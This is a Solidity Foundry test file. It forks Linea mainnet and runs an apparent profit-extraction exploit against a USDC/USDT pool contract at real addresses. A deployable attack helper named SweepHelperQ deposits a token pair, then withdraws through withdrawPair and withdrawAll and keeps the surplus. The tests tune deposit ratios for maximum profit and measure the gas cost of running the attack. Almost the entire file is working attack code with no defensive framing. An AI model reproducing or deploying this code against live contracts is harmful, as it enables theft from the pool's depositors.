// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20q { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); function transferFrom(address,address,uint256) external returns(bool); }
interface IPCLq {
    function deposit(uint256) external;
    function depositPair(uint256,uint256,bool) external;
    function withdrawAll() external returns (uint256);
    function withdrawPair(uint256,bool,uint256,uint256) external returns (uint256,uint256);
    function balanceOf(address,uint256) external view returns (uint256);
}
contract SweepHelperQ {
    address constant USDC = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT = 0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL = 0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) { return 0xf23a6e61; }
    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata) external pure returns (bytes4) { return 0xbc197c81; }
    function supportsInterface(bytes4 interfaceId) external pure returns (bool) { return interfaceId == 0x01ffc9a7 || interfaceId == 0x4e2312e0; }
    function attack(uint256 a0, uint256 a1, uint256 minProfit) external returns (uint256 out0, uint256 out1) {
        if (a0 > 0) require(IERC20q(USDC).transferFrom(msg.sender, address(this), a0));
        if (a1 > 0) require(IERC20q(USDT).transferFrom(msg.sender, address(this), a1));
        IERC20q(USDC).approve(PCL, type(uint256).max);
        IERC20q(USDT).approve(PCL, type(uint256).max);
        IPCLq(PCL).depositPair(a0, a1, true);
        uint256 sh = IPCLq(PCL).balanceOf(address(this), 1);
        require(sh > 1, "no shares");
        IPCLq(PCL).withdrawPair(sh - 1, true, 0, 0);
        IPCLq(PCL).withdrawAll();
        out0 = IERC20q(USDC).balanceOf(address(this));
        out1 = IERC20q(USDT).balanceOf(address(this));
        require(out0 + out1 >= a0 + a1 + minProfit, "min profit");
        if (out0 > 0) IERC20q(USDC).transfer(msg.sender, out0);
        if (out1 > 0) IERC20q(USDT).transfer(msg.sender, out1);
    }
}
contract EX53Opt2 is Test {
    uint256 constant PIN = 32957423;
    address constant ATK = address(0x1234567890AbcdEF1234567890aBcdef12345678);
    address constant USDC = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT = 0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL = 0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    function setUp() public { vm.createSelectFork("https://rpc.linea.build", PIN); }
    function runPair(uint256 a0,uint256 a1) internal returns (int256 delta, uint256 out0, uint256 out1) {
        uint256 snap=vm.snapshotState();
        deal(USDC,ATK,a0,false); deal(USDT,ATK,a1,false);
        vm.startPrank(ATK);
        IERC20q(USDC).approve(PCL,type(uint256).max); IERC20q(USDT).approve(PCL,type(uint256).max);
        (bool ok,)=PCL.call(abi.encodeWithSignature("depositPair(uint256,uint256,bool)",a0,a1,true));
        if(ok){
            uint256 sh=IPCLq(PCL).balanceOf(ATK,1);
            if(sh>1) PCL.call(abi.encodeWithSignature("withdrawPair(uint256,bool,uint256,uint256)",sh-1,true,0,0));
            PCL.call(abi.encodeWithSignature("withdrawAll()"));
            out0=IERC20q(USDC).balanceOf(ATK); out1=IERC20q(USDT).balanceOf(ATK);
            delta=int256(out0+out1)-int256(a0+a1);
        } else { delta=-888888888; }
        vm.stopPrank();
        vm.revertToState(snap);
    }
    function test_Opt500() public {
        uint256[10] memory a0s=[uint256(12e6),14e6,16e6,18e6,20e6,22e6,24e6,26e6,28e6,30e6];
        for(uint i;i<a0s.length;i++){
            int256 d; uint256 o0; uint256 o1;
            (d,o0,o1)=runPair(a0s[i], 500e6-a0s[i]);
            emit log_named_uint("a0",a0s[i]); emit log_named_int("  delta",d); emit log_named_uint("  out0",o0); emit log_named_uint("  out1",o1);
        }
        (int256 d,,)=runPair(18e6, 480e6); emit log_named_int("total498_delta",d);
        (int256 d2,,)=runPair(15e6, 480e6); emit log_named_int("total495_delta",d2);
    }
    function test_HelperGas() public {
        uint256 a0=20e6; uint256 a1=480e6;
        deal(USDC,ATK,a0,false); deal(USDT,ATK,a1,false);
        vm.startPrank(ATK);
        uint256 g0=gasleft();
        SweepHelperQ h=new SweepHelperQ();
        uint256 g1=gasleft();
        IERC20q(USDC).approve(address(h),type(uint256).max);
        IERC20q(USDT).approve(address(h),type(uint256).max);
        uint256 g2=gasleft();
        (uint256 o0,uint256 o1)=h.attack(a0,a1,1);
        uint256 g3=gasleft();
        vm.stopPrank();
        emit log_named_uint("deploy_gas",g0-g1);
        emit log_named_uint("approve_gas",g1-g2);
        emit log_named_uint("attack_gas",g2-g3);
        emit log_named_int("delta",int256(o0+o1)-int256(a0+a1));
        emit log_named_address("helper",address(h));
    }
}
